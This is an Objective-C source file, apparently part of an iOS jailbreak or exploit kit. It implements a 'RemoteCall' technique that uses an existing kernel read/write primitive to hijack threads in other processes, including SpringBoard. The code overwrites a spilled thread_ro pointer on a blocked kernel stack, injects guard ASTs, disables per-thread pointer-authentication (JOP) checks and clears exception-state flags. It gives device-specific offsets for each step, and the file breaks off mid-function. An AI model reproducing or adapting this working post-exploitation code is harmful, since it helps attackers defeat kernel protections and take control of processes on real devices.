// Legacy 24B156 RemoteCall path used by the bundled Demo.

#import <Foundation/Foundation.h>
#import "krw_private.h"
#import "rc_compat.h"
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <pthread.h>
#import <dlfcn.h>
#import <string.h>
#import <stdlib.h>
#import <sys/sysctl.h>
#import <sys/time.h>

#ifndef MPO_PROVISIONAL_ID_PROT_OPTOUT
#define MPO_PROVISIONAL_ID_PROT_OPTOUT 0x8000
#endif

typedef struct {
    uint64_t __x[29];
    uint64_t __fp;
    uint64_t __lr;
    uint64_t __sp;
    uint64_t __pc;
    uint32_t __cpsr;
    uint32_t __flags;
} rc_thread_state64;

#define RC_EXCEPTION_MSG_SIZE   0x160
#define RC_EXCEPTION_REPLY_SIZE 0x13c

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t exception;
    uint32_t codeCnt;
    uint64_t codeFirst;
    uint64_t codeSecond;
    uint32_t flavor;
    uint32_t old_stateCnt;
    rc_thread_state64 threadState;
    uint64_t padding[2];
} rc_exception_message;

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t RetCode;
    uint32_t flavor;
    uint32_t new_stateCnt;
    rc_thread_state64 threadState;
} __attribute__((packed)) rc_exception_reply;

static mach_port_t rc_create_exception_port(void)
{
    mach_port_options_t options = {
        .flags = MPO_INSERT_SEND_RIGHT | MPO_PROVISIONAL_ID_PROT_OPTOUT,
        .mpl   = { .mpl_qlimit = 0 }
    };
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0, &port);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] mach_port_construct failed kr=%#x (%s)", kr,
              mach_error_string(kr));
        return MACH_PORT_NULL;
    }
    return port;
}

static void rc_reply_with_state(rc_exception_message *exc,
                                rc_thread_state64 *state)
{
    uint8_t replyBuf[RC_EXCEPTION_REPLY_SIZE] = {0};
    rc_exception_reply *reply = (rc_exception_reply *)replyBuf;
    reply->Head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply->Head.msgh_size = RC_EXCEPTION_REPLY_SIZE;
    reply->Head.msgh_remote_port = exc->Head.msgh_remote_port;
    reply->Head.msgh_local_port = MACH_PORT_NULL;
    reply->Head.msgh_id = exc->Head.msgh_id + 100;
    reply->NDR = exc->NDR;
    reply->RetCode = 0;
    reply->flavor = ARM_THREAD_STATE64;
    reply->new_stateCnt = ARM_THREAD_STATE64_COUNT;
    memcpy(&reply->threadState, state, sizeof(rc_thread_state64));
    kern_return_t kr = mach_msg((mach_msg_header_t *)replyBuf, MACH_SEND_MSG,
                                RC_EXCEPTION_REPLY_SIZE, 0, MACH_PORT_NULL,
                                MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] exception reply failed kr=%#x (%s)", kr,
              mach_error_string(kr));
    }
}

static uint64_t rc_unpac_ptr(uint64_t v)
{
    if (!v) return 0;
    // The kernel VA space is 39-bit wide: bits 63..39 are sign extension in
    // the clear, and the ptrauth discriminator replaces them after signing.
    // 24B156 confirmed this: a signed kstackptr read back as
    // 0x0fc4eb676d48bf30, whose 40-bit mask lands outside any canonical
    // range while the 39-bit form 0xffffffe76d48bf30 is a 16K-aligned
    // saved-state block.  Keep bits 38..0 and sign-extend bit 38.
    return (v & 0x7FFFFFFFFFULL) | 0xFFFFFF8000000000ULL;
}

// ---------------------------------------------------------------------------
// RemoteCall core for iOS 27.2.1 (24B156, A13)
//
// Mechanism (same as darksword's TaskRop, offsets re-measured for 27):
//  1. A suspended syscall thread is pointed at thread_set_exception_ports()
//     with a suspended dummy thread as its argument.  The dummy's lck_mtx
//     owner field is set to this thread's ctid first, so the kernel blocks
//     inside thread_set_exception_ports_internal() *after* it fetched
//     tro = get_thread_ro(dummy) into a stack local.
//  2. The tro local on the syscall thread's kernel stack is overwritten with
//     the target thread's tro.  Releasing the mutex lets the kernel install
//     our exception port into the target's thread_ro through its own,
//     authorized zalloc_ro path.
//  3. A guard AST is injected into the target thread (mach_exc_info + ast).
//     The non-fatal EXC_GUARD is delivered to our port, giving us the
//     thread's state.  Every reply goes through thread_set_state, which
//     re-signs the JOP hash, so we never patch the saved state directly.
//  4. The thread is parked on an unmapped PC; every remote call consumes the
//     parked fault, runs the function, and re-parks the thread on the return
//     fault.  Finally the original state restores the thread.
// ---------------------------------------------------------------------------

// Live-verified offsets (24B156, A13).
#define RC_TASK_THREADS         0x50    // task.threads queue head (next at +0x50)
#define RC_TASK_EXC_GUARD       0x5ec   // task_exc_guard (32-bit)
#define RC_PROC_NAME            0x55c
#define RC_THREAD_CHAIN         0x3f8   // thread.task_threads.next
#define RC_THREAD_T_TRO         0x408
#define RC_THREAD_MUTEX_DATA    0x430   // thread.ast(0x424)+4 = mutex, state.data at +8
#define RC_THREAD_CTID          0x4d8   // ctid: unlock fast path reads current_thread+0x4d8 as owner
#define RC_TRO_TASK             0x28
#define RC_TRO_EXC_ACTIONS      0x30
#define RC_THREAD_AST           0x424   // statically verified in ast_taken
#define RC_CPU_DATA_P           0x1b0   // thread.machine.cpuDatap
#define RC_CPU_ACTIVE_THREAD    0x30    // cpu_data.active_thread
#define RC_CPU_PENDING_AST      0x4c    // cpu_data.cpu_pending_ast
#define RC_THREAD_EXC_OSREASON  0x3a8
#define RC_THREAD_EXC_CODE      0x3b0
#define RC_THREAD_EXC_SUBCODE   0x3b8
// 24B156 machine_thread starts at thread+0x100.  machine_thread_create
// (static 0xa2df4b4 / 0xa2df4e4) zeroes arm_machine_flags and stores 1 when
// task->disable_user_jop (task+0x358) is set, so in this build
// ARM_MACHINE_THREAD_DISABLE_USER_JOP is bit 0.  thread+0x104..0x107 is the
// alignment padding before machine.contextData at 0x108.  With the bit set,
// machine_thread_state_convert_{to,from}_user take the early NO_PTRAUTH
// return and exception-reply states are applied without authenticating
// pc/lr with the target's process JOP key -- required for platform tasks
// such as SpringBoard, whose key a userland signer cannot reproduce.
#define RC_THREAD_MACHINE_FLAGS 0x100
#define RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP 0x1
// thread->options (uint16_t at thread+0xc8; verified in 24B156
// thread_set_state_internal as `ldrsh w8,[x19,#0xc8]; tbz w8,#0x1f`).
// TH_IN_MACH_EXCEPTION makes thread_set_state_allowed deny a cross-task
// state change on a platform target and emit a *fatal* MACH_PORT guard
// (reason 12, kGUARD_EXC_THREAD_SET_STATE class) -- that is what killed
// SpringBoard on the first signed-state attempts.  exception_deliver sets
// the bit when it delivers and clears it on exit, so clearing it on the
// parked target before each reply is the sanctioned fast path the kernel
// itself takes for same-task handlers.  It is a bit-CLEAR, so it needs the
// exact zero store, not the max carrier.
#define RC_THREAD_OPTIONS 0xc8
#define RC_TH_IN_MACH_EXCEPTION 0x8000

#define RC_AST_MACH_EXCEPTION       0x1000
#define RC_OS_REASON_GUARD          23
#define RC_GUARD_TYPE_MACH_PORT     0x1
// > MAX_OPTIONAL_kGUARD_EXC_CODE: never fatal, even if the task has
// TASK_EXC_GUARD_MP_FATAL set (that bit is only honored for reasons that are
// not "always non-fatal").
#define RC_GUARD_EXC_NON_FATAL      0x00100000
// 13432 mach-port guard flags (verified in mach_port_guard_ast):
// MP_DELIVER=bit4, MP_ONCE=bit5, MP_CORPSE=bit6, MP_FATAL=bit7.
#define RC_TASK_EXC_GUARD_MP_DELIVER 0x10

#define RC_EA_STRIDE      0x20
#define RC_EA_PORT        0x00
#define RC_EA_FLAVOR      0x08
#define RC_EA_BEHAVIOR    0x0c
#define RC_EXC_GUARD_TYPE       12
#define RC_EXC_BAD_ACCESS_TYPE  1
#define RC_FAKE_LR        0x401
#define RC_EXC_BEHAVIOR   (EXCEPTION_STATE | MACH_EXCEPTION_CODES)
#define RC_INSTALL_MASK   (EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS)
#define RC_LOCK_RELEASE  0x40000000     // lck_mtx: NEEDS_WAKEUP, owner 0

// pthread private API used to build suspended threads.
extern int pthread_create_suspended_np(pthread_t * __restrict,
    const pthread_attr_t * __restrict, void *(*)(void *), void *);
extern mach_port_t pthread_mach_thread_np(pthread_t);

// Kernel pointer accepted for reads.  The zone map's placement moves with
// KASLR and the device's RAM: threads have been seen at 0xffffffdf (GEN1)
// and at 0xffffffe5 (DATA) on different boots.  Accept the whole kernel area
// below the image; actual mappedness is checked with kvtophys before every
// read, which is safe (it only walks page tables).
static BOOL rc_kptr_ok(uint64_t v)
{
    if (!v || (v >> 48) != 0xffff) return NO;
    uint64_t top = v >> 32;
    return top >= 0xffffffc0 && top <= 0xfffffff0;
}

static BOOL rc_read_safe(uint64_t va, void *out, size_t len)
{
    if (!rc_kptr_ok(va) || !rc_kptr_ok(va + len - 1)) return NO;
    return kreadbuf(va, out, len) == 0;
}

static uint64_t rc64_safe(uint64_t va)
{
    uint64_t v = 0;
    rc_read_safe(va, &v, 8);
    return v;
}

static uint32_t rc32_safe(uint64_t va)
{
    uint32_t v = 0;
    rc_read_safe(va, &v, 4);
    return v;
}

// Disable user JOP on a target thread (24B156).  Platform tasks have
// task->disable_user_jop clear, so their exception-reply state is PAC-signed
// with a per-task JOP key that userland cannot reproduce.  The kernel's
// conversion path instead honours a raw state once the target thread's
// machine flags carry ARM_MACHINE_THREAD_DISABLE_USER_JOP (bit 0 at
// thread+0x100): machine_thread_state_convert_from_user then returns
// KERN_SUCCESS with NO_PTRAUTH and no authentication, which is exactly what
// a RemoteCall park/reply needs.
//
// The write goes through the H12 max carrier, whose value must have both
// 32-bit lanes nonzero (a 0x17 value with a zero high lane was rejected,
// leaving the target unchanged, while the same qword with a nonzero high
// lane stored).  The high lane of the qword at thread+0x100 is the four
// padding bytes before machine.contextData; setting it to 1 is never read
// and makes the value acceptable.  This is a direct max store (no transient
// zero), so a rejected write leaves the thread untouched.
static BOOL rc_target_disable_user_jop(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return NO;
    uint64_t q = 0;
    if (!rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q, 8)) {
        NSLog(@"[rc] jop: flags read failed thread=%#llx", thread);
        return NO;
    }
    uint32_t flags = (uint32_t)q;
    uint32_t pad = (uint32_t)(q >> 32);
    NSLog(@"[rc] jop: thread=%#llx flags=%#x pad=%#x", thread, flags, pad);
    if (flags & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP) {
        NSLog(@"[rc] jop: already disabled");
        return YES;
    }
    uint64_t desired = (1ULL << 32) |
        (uint64_t)(flags | RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP);
    int r = krw_kmax64(thread + RC_THREAD_MACHINE_FLAGS, desired);
    uint64_t q2 = 0;
    BOOL readOK = rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q2, 8);
    uint32_t flags2 = (uint32_t)q2;
    BOOL ok = (r == 0) && readOK &&
        (flags2 & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP);
    NSLog(@"[rc] jop: kmax r=%d flags_now=%#x pad_now=%#x ok=%d", r, flags2,
          readOK ? (uint32_t)(q2 >> 32) : 0, ok);
    return ok;
}

// Clear TH_IN_MACH_EXCEPTION on a thread parked in one of our exception
// sessions.  Without this, the exception reply's thread_set_state_allowed
// takes the cross-task branch (current task is ours, target is SpringBoard),
// emits a fatal kGUARD_EXC_THREAD_SET_STATE guard and kills the target.
// The bit is bit 15 of the uint16_t options at thread+0xc8; the qword there
// also holds wake_active/at_safe_point/sched_saved_run_weight, all of which
// are transient scheduling state of a thread blocked on a port.
//
// The native zero graph on this H12 device republishes parser residue
// instead of zero (observed 0x1c01a at this address), so a plain zero64 is
// not an exact clear.  write64ExactAtAddress(addr, 0) takes the H12 direct
// zero branch and stores zero through the prepared exact-scratch graph.
// After a true zero, a max store of [padding=1][options] is exact under
// either a 64-bit or per-lane carrier.  We only require the bit to be clear
// before replying; restoring the other option bits is best effort.
static BOOL rc_target_clear_in_mach_exception(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return NO;
    uint64_t q = 0;
    if (!rc_read_safe(thread + RC_THREAD_OPTIONS, &q, 8)) {
        NSLog(@"[rc] tss: options read failed thread=%#llx", thread);
        return NO;
    }
    if (!(q & RC_TH_IN_MACH_EXCEPTION)) return YES;
    uint64_t desiredOptions = q & 0xffffULL & ~(uint64_t)RC_TH_IN_MACH_EXCEPTION;
    int r0 = krw_kwrite64_exact(thread + RC_THREAD_OPTIONS, 0);
    uint64_t q1 = 0;
    BOOL read1 = rc_read_safe(thread + RC_THREAD_OPTIONS, &q1, 8);
    if (r0 != 0 || !read1 || (q1 & RC_TH_IN_MACH_EXCEPTION)) {
        NSLog(@"[rc] tss: exact zero failed q=%#llx r=%d now=%#llx", q, r0, q1);
        return NO;
    }
    int r1 = krw_kmax64(thread + RC_THREAD_OPTIONS,
                        (1ULL << 32) | desiredOptions);
    uint64_t q2 = 0;
    BOOL read2 = rc_read_safe(thread + RC_THREAD_OPTIONS, &q2, 8);
    BOOL ok = read2 && !(q2 & RC_TH_IN_MACH_EXCEPTION);
    NSLog(@"[rc] tss: options %#llx zero r=%d -> %#llx max r=%d -> %#llx "
          "want=%#llx ok=%d", q, r0, q1, r1, q2, desiredOptions, ok);
    return ok;
}

// Trusted-provenance reads (the pointer comes from a validated kobject or
// thread struct): plain kread after the canonical range check, no page-table
// walk.  kvtophys-gated reads are reserved for untrusted pointers.
static uint64_t rc64_fast(uint64_t va)
{
    if (!rc_kptr_ok(va)) return 0;
    return kread64(va);
}

static uint64_t rc_tro_of(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return 0;
    uint64_t tro = rc64_fast(thread + RC_THREAD_T_TRO);
    if (!rc_kptr_ok(tro)) return 0;
    if (rc64_fast(tro) != thread) return 0;
    return tro;
}

// Resolve a thread port name in our own task to its kernel thread struct.
static uint64_t rc_thread_by_port(mach_port_t port)
{
    uint64_t thr = task_get_ipc_port_kobject(task_self(), port);
    return rc_tro_of(thr) ? thr : 0;
}

// Compare a process name through the acknowledged bulk cache, whose copyout
// window is only 16 bytes.  p_comm sits at 0x55c, so the aligned window at
// 0x550 carries just the first four characters: most processes are rejected
// after that one window, and only a prefix match spends the second window.
// Returns 1 = match, 0 = different name, -1 = the window read failed.
static int rc_proc_comm_check(uint64_t proc, const char *name)
{
    const size_t off = RC_PROC_NAME & 0xF;         // 0xc
    const size_t firstAvail = 16 - off;            // 4
    size_t nlen = strlen(name);
    if (nlen == 0) return 0;
    if (nlen > firstAvail + 16) {                  // cannot be a p_comm
        char buf[24] = {0};
        if (nlen + 1 > sizeof(buf)) return 0;
        if (!rc_read_safe(proc + RC_PROC_NAME, buf, nlen + 1)) return -1;
        return strncmp(buf, name, nlen) == 0;
    }
    const uint64_t window = proc + (RC_PROC_NAME & ~0xFULL);
    char first[16] = {0};
    if (!rc_read_safe(window, first, sizeof(first))) return -1;
    size_t check = nlen < firstAvail ? nlen : firstAvail;
    if (memcmp(first + off, name, check) != 0) return 0;
    if (nlen < firstAvail) return first[off + nlen] == '\0' ? 1 : 0;
    char second[16] = {0};
    if (!rc_read_safe(window + 16, second, sizeof(second))) return -1;
    if (nlen == firstAvail) return second[0] == '\0' ? 1 : 0;
    size_t rest = nlen - firstAvail;
    if (rest > sizeof(second)) return 0;
    if (memcmp(second, name + firstAvail, rest) != 0) return 0;
    if (rest < sizeof(second)) return second[rest] == '\0' ? 1 : 0;
    return 1;
}

static uint64_t rc_proc_by_name_once(const char *name)
{
    uint64_t allproc = ksymbol(allproc);
    if (!allproc) {
        NSLog(@"[rc] proc: allproc symbol missing");
        return 0;
    }
    static BOOL loggedAllproc;
    if (!loggedAllproc) {
        loggedAllproc = YES;
        uint64_t slide = gSystemInfo.kernelConstant.slide;
        NSLog(@"[rc] allproc=%#llx slide=%#llx static_allproc=%#llx",
              allproc, slide, allproc - slide);
    }
    uint64_t cur = kread_ptr(allproc);
    for (int i = 0; cur && i < 2048; i++) {
        int match = -1;
        // Single reads fail transiently (one failed model load used to end
        // the walk after ~50 procs); retry the name and the list pointer a
        // few times before giving up on that particular read.
        for (int t = 0; t < 3 && match < 0; t++) {
            match = rc_proc_comm_check(cur, name);
            if (match < 0) usleep(50000);
        }
        if (match == 1) return cur;
        uint64_t next = 0;
        for (int t = 0; t < 3 && !next; t++) {
            next = kread64(cur);
            if (!next) usleep(50000);
        }
        if (!next || next == cur || next == allproc) break;
        cur = next;
        if ((i & 0x7f) == 0x7f) {
            NSLog(@"[rc] proc: walk %d cur=%#llx", i + 1, cur);
        }
    }
    return 0;
}

static uint64_t rc_proc_by_name(const char *name)
{
    for (int attempt = 0; attempt < 3; attempt++) {
        uint64_t proc = rc_proc_by_name_once(name);
        if (proc) return proc;
        if (attempt < 2) {
            NSLog(@"[rc] proc: %s walk incomplete, retry %d", name, attempt + 1);
            sleep(1);
        }
    }
    return 0;
}

static int rc_task_threads2(uint64_t task, uint64_t *out, int max)
{
    uint64_t head = task + RC_TASK_THREADS;
    uint64_t cur = rc64_fast(head);
    int count = 0;
    for (int i = 0; i < max + 16 && cur && cur != head; i++) {
        if (!rc_kptr_ok(cur)) break;
        uint64_t tro = rc_tro_of(cur);
        if (tro && rc64_fast(tro + RC_TRO_TASK) == task) {
            if (count < max) out[count++] = cur;
        }
        uint64_t next = rc64_fast(cur + RC_THREAD_CHAIN);
        if (next == cur) break;
        cur = next;
    }
    return count;
}

// The blocked syscall thread's kernel saved state.  24B156 keeps
// machine.kstackptr at thread+0x150: the context-switch path does
// `add x2, x0, #0x150; ldr x1, [x2]; autda x1, x2` (modifier 0x6d42<<48)
// and restores x19-x28 from [x1], fp/lr at 0x50/0x58 and sp at [x1+0x60].
// The field is written on the first switch-in, so it reads zero while the
// pthread is still suspended; it must be sampled after the syscall thread
// has entered the kernel and blocked.  The stored value is PAC-signed and
// the kernel VA space is 39-bit, so rc_unpac_ptr recovers it exactly.
static uint64_t rc_stack_saved_state(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return 0;
    uint64_t rawv = 0;
    for (int attempt = 0; attempt < 80; attempt++) {
        rawv = rc64_fast(thread + 0x150);
        if (rawv) break;
        usleep(25000);
    }
    uint64_t unp = rc_unpac_ptr(rawv);
    NSLog(@"[rc] install: kstackptr raw=%#llx unp=%#llx off=%#x", rawv, unp,
          (uint32_t)(unp & 0x3fff));
    if (!unp || (unp & 7)) return 0;
    uint64_t top = unp >> 32;
    if (top < 0xffffff80 || top > 0xfffffff0) return 0;
    return unp;
}

// thread_set_exception_ports_internal (0xfffffff00a16525c, 24B156) fetches
// tro = get_thread_ro(thread) before the inlined lck_mtx_lock and keeps it
// in x27 across the blocking slow-path call at 0xa165388; the post-lock
// code loads [x27,#0x30] (tro_exc_actions).  struct arm_kernel_saved_state
// stores x19..x28 at offsets 0x00..0x48, so the blocked thread's tro local
// is exactly the qword at kstackptr+0x40.  Overwrite that one slot: the
// wake-up restores x27 from it and the syscall installs our action on the
// target's thread_ro.  One 8-byte store; no kernel-stack read is performed
// (bulk-reading a stack page wedges the transport).
// thread_set_exception_ports_internal calls lck_mtx_lock at 0xa165388 and
// continues at 0xa16538c.  lck_mtx_lock (0xa16d09c) saves the incoming x27
// (the tro pointer) at [sp+0x18] (stp x28,x27,[sp,#0x10]) and then reuses
// x27 as scratch, so the
// register slot in the context-saved state carries the callee's value, not
// tro.  The frame is found by its saved return address; with
// fp = sp+0x60 the spill sits at fp-0x48.
#define RC_LR_AFTER_MTX_LOCK 0xfffffff00a16538cULL
#define RC_MTX_X27_SPILL_FROM_FP (-0x48)

static uint64_t rc_find_spilled_tro(uint64_t kstack)
{
    uint64_t fp = rc64_safe(kstack + 0x50);
    uint64_t sp = rc64_safe(kstack + 0x60);
    uint64_t slide = gSystemInfo.kernelConstant.slide;
    uint64_t wantLr = RC_LR_AFTER_MTX_LOCK + slide;
    NSLog(@"[rc] install: saved fp=%#llx sp=%#llx slide=%#llx wantLr=%#llx",
          fp, sp, slide, wantLr);
    for (int i = 0; i < 20; i++) {
        if (!rc_kptr_ok(fp) || fp <= sp || fp >= kstack) break;
        uint64_t lr = rc_unpac_ptr(rc64_safe(fp + 8));
        uint64_t prev = rc_unpac_ptr(rc64_safe(fp));
        if (!(i & 3) || lr == wantLr) {
            NSLog(@"[rc] install: frame %d fp=%#llx lr=%#llx", i, fp, lr);
        }
        if (lr == wantLr) {
            return fp + RC_MTX_X27_SPILL_FROM_FP;
        }
        fp = prev;
    }
    return 0;
}

static BOOL rc_patch_slot(uint64_t slot, uint64_t dummyTro, uint64_t targetTro)
{
    NSLog(@"[rc] install: patch slot=%#llx old=%#llx new=%#llx", slot, dummyTro,
          targetTro);
    // Canary: max(slot, dummyTro-1) stores the needle back unchanged, so a
    // successful carrier load proves a stack address is accepted without
    // altering the blocked thread's state.
    int c = krw_kmax64(slot, dummyTro - 1);
    NSLog(@"[rc] install: x27 canary r=%d", c);
    if (c != 0) return NO;
    if (targetTro > dummyTro) {
        int r = krw_kmax64(slot, targetTro);
        NSLog(@"[rc] install: x27 max r=%d", r);
        return r == 0;
    }
    int r = krw_kwrite64_exact(slot, targetTro);
    NSLog(@"[rc] install: x27 exact r=%d", r);
    if (r != 0) {
        // The composed route clears the target first; put the needle back so
        // a released thread never resumes with a null tro.
        int rr = krw_kmax64(slot, dummyTro);
        NSLog(@"[rc] install: x27 restore r=%d", rr);
        return NO;
    }
    return YES;
}

// Defined in the session section; the installer bootstraps the syscall
// thread through the exception-reply path.
static BOOL rc_wait_exception(mach_port_t port, rc_exception_message *exc,
                              int timeoutMs);
static void rc_reply(rc_exception_message *exc, rc_thread_state64 *state);

// Set when a blocked syscall thread could not be released: further installs
// in this process would corrupt kernel lock state and a process exit while
// the fake-owned mutex still has a waiter can hang the system.
static int g_rcSessionUnsafe = 0;

// Run the trojan install.  Returns YES when the target tro's actions were
// verified to point at exPort.
static BOOL rc_install_actions(uint64_t targetThread, uint64_t targetTro,
                               mach_port_t exPort)
{
    if (g_rcSessionUnsafe) {
        NSLog(@"[rc] install: refusing, previous session left unsafe state");
        return NO;
    }
    void *dummyFn = dlsym(RTLD_DEFAULT, "getpid");
    void *callFn = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    if (!dummyFn || !callFn) return NO;

    // --- resolve the dummy thread (its tro is the needle) ------------------
    pthread_t dummyPt = NULL;
    if (pthread_create_suspended_np(&dummyPt, NULL,
            (void *(*)(void *))dummyFn, NULL) != 0) return NO;
    mach_port_t dummyPort = pthread_mach_thread_np(dummyPt);
    uint64_t dummyThread = rc_thread_by_port(dummyPort);
    if (!dummyThread) {
        NSLog(@"[rc] install: cannot resolve dummy thread");
        return NO;
    }
    uint64_t dummyTro = rc64_fast(dummyThread + RC_THREAD_T_TRO);
    // Diagnostic: prove whether the atomic-max carrier lands a high-half-only
    // change, on the harmless suspended dummy's ast qword.
    {
        uint64_t dq = rc64_safe(dummyThread + RC_THREAD_AST - 4);
        uint64_t dnq = dq | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
        int tr = krw_kmax64(dummyThread + RC_THREAD_AST - 4, dnq);
        uint64_t db = rc64_safe(dummyThread + RC_THREAD_AST - 4);
        NSLog(@"[rc] astcarrier: q=%#llx r=%d back=%#llx", dq, tr, db);
    }
    // The fake owner is this installer thread (upstream's g_RC_selfThreadCtid):
    // lck_mtx_lock only parks the contended thread on the mutex turnstile when
    // the recorded owner is a *running* thread.  With a suspended owner the
    // waiter stays runnable in the kernel, never saves tro on its stack, and
    // the released syscall completes with the real dummy tro.
    uint64_t selfThread = rc_thread_by_port(mach_thread_self());
    uint32_t ownerCtid = selfThread ? rc32_safe(selfThread + RC_THREAD_CTID) : 0;
    uint64_t mutexQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    uint32_t mutexData = (uint32_t)mutexQword;
    uint32_t mutexTail = (uint32_t)(mutexQword >> 32);
    NSLog(@"[rc] install: dummy=%#llx tro=%#llx self=%#llx ctid=%u "
          "mutex=%#x tail=%#x", dummyThread, dummyTro, selfThread, ownerCtid,
          mutexData, mutexTail);
    if (!dummyTro || !ownerCtid || ownerCtid >= RC_LOCK_RELEASE ||
        mutexData != 0 || mutexTail != 0) {
        NSLog(@"[rc] install: dummy state not usable");
        return NO;
    }

    usleep(250000);

    // --- create the syscall thread; its stack is read after it blocks ------
    pthread_t callPt = NULL;
    if (pthread_create_suspended_np(&callPt, NULL,
            (void *(*)(void *))0x1, NULL) != 0) return NO;
    mach_port_t callPort = pthread_mach_thread_np(callPt);
    uint64_t callThread = rc_thread_by_port(callPort);
    if (!callThread) {
        NSLog(@"[rc] install: cannot resolve call thread");
        return NO;
    }
    NSLog(@"[rc] install: call thread=%#llx (stack read post-block)",
          callThread);
    usleep(250000);

    // --- arm the block: dummy mutex looks owned by our live thread ---------
    int mr = krw_kmax64(dummyThread + RC_THREAD_MUTEX_DATA, (uint64_t)ownerCtid);
    uint32_t mutexNow = rc32_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    NSLog(@"[rc] install: block write r=%d mutex=%#x", mr, mutexNow);
    if (mr != 0 || mutexNow != ownerCtid) return NO;

    // --- bootstrap the syscall thread through the exception-reply path -----
    mach_port_t callMon = rc_create_exception_port();
    kern_return_t setKr = thread_set_exception_ports(callPort,
        EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT,
        callMon, RC_EXC_BEHAVIOR, ARM_THREAD_STATE64);
    kern_return_t resKr = thread_resume(callPort);
    rc_exception_message bootExc;
    BOOL gotFault = callMon && rc_wait_exception(callMon, &bootExc, 5000);
    NSLog(@"[rc] install: bootstrap set=%#x resume=%#x fault=%d pc=%#llx "
          "sp=%#llx", setKr, resKr, gotFault,
          gotFault ? bootExc.threadState.__pc : 0,
          gotFault ? bootExc.threadState.__sp : 0);
    if (setKr != KERN_SUCCESS || resKr != KERN_SUCCESS || !gotFault) {
        uint64_t rel = RC_LOCK_RELEASE;
        krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &rel, 8);
        return NO;
    }
    rc_thread_state64 st = bootExc.threadState;
    st.__pc = (uint64_t)(uintptr_t)callFn;
    st.__lr = RC_FAKE_LR;
    st.__x[0] = dummyPort;
    st.__x[1] = RC_INSTALL_MASK;
    st.__x[2] = exPort;
    st.__x[3] = RC_EXC_BEHAVIOR;
    st.__x[4] = ARM_THREAD_STATE64;
    rc_reply(&bootExc, &st);

    // --- decide whether the syscall thread actually blocked ---------------
    // If the MIG wrapper returns on its own (validation failure or the lock
    // was taken), the thread resumes at RC_FAKE_LR and faults on callMon.
    // A message here means there is no blocked frame to patch.
    usleep(150000);
    rc_exception_message early;
    BOOL earlyFault = callMon && rc_wait_exception(callMon, &early, 400);
    NSLog(@"[rc] install: post-reply fault=%d pc=%#llx lr=%#llx", earlyFault,
          earlyFault ? early.threadState.__pc : 0,
          earlyFault ? early.threadState.__lr : 0);

    // --- redirect the tro local (x27) in the blocked thread's saved state --
    // thread_set_exception_ports_internal keeps tro = get_thread_ro(dummy)
    // in x27 across the blocking lck_mtx_lock; struct arm_kernel_saved_state
    // stores x27 at kstackptr+0x40.  Wait until that slot actually holds the
    // needle: if the syscall thread is still spinning before it parks, the
    // saved state is stale and an early patch would be overwritten.  Only
    // 8-byte reads of the stack are used; a 4 KB bulk read wedges the carrier.
    uint64_t kstack = 0;
    uint64_t slot = 0;
    BOOL needle = NO;
    for (int i = 0; i < 10 && !needle; i++) {
        if (i) usleep(200000);
        uint64_t ks = rc_stack_saved_state(callThread);
        if (!ks) continue;
        kstack = ks;
        if (!slot) slot = rc_find_spilled_tro(ks);
        uint64_t reg = rc64_safe(ks + 0x40);
        uint64_t spilled = slot ? rc64_safe(slot) : 0;
        NSLog(@"[rc] install: iter %d kstack=%#llx x27=%#llx slot=%#llx "
              "spill=%#llx", i, ks, reg, slot, spilled);
        if (spilled == dummyTro) {
            needle = YES;
        } else if (reg == dummyTro) {
            slot = ks + 0x40;
            needle = YES;
        }
    }
    BOOL patched = NO;
    if (needle) {
        patched = rc_patch_slot(slot, dummyTro, targetTro);
        NSLog(@"[rc] install: slot after patch=%#llx", rc64_safe(slot));
    } else {
        NSLog(@"[rc] install: needle not on stack, skipping patch");
    }
    NSLog(@"[rc] install: patched=%d", patched);

    // --- release + kick + verify -------------------------------------------
    uint64_t relQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    relQword = (relQword & 0xffffffff00000000ULL) | RC_LOCK_RELEASE;
    int rr = -1;
    uint64_t relNow = 0;
    for (int attempt = 0; attempt < 4; attempt++) {
        rr = krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &relQword, 8);
        relNow = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
        if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) break;
        usleep(100000);
    }
    kern_return_t kick = KERN_FAILURE;
    if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) {
        kick = thread_set_exception_ports(dummyPort, 0, exPort,
            RC_EXC_BEHAVIOR, ARM_THREAD_STATE64);
    } else {
        g_rcSessionUnsafe = 1;
        NSLog(@"[rc] install: release verify failed, skipping kick");
    }
    NSLog(@"[rc] install: release r=%d now=%#llx kick=%#x", rr, relNow, kick);
    if (slot) {
        NSLog(@"[rc] install: slot after kick=%#llx", rc64_safe(slot));
    }

    BOOL installed = NO;
    {
        // One proof read: the kernel stores the actions array pointer at
        // tro+0x30 while installing.  The guard exception that
        // rc_session_start waits for is the real end-to-end proof; keep the
        // transport footprint minimal because model loads are flaky.
        usleep(700000);
        uint64_t actionsPtr = rc64_safe(targetTro + RC_TRO_EXC_ACTIONS);
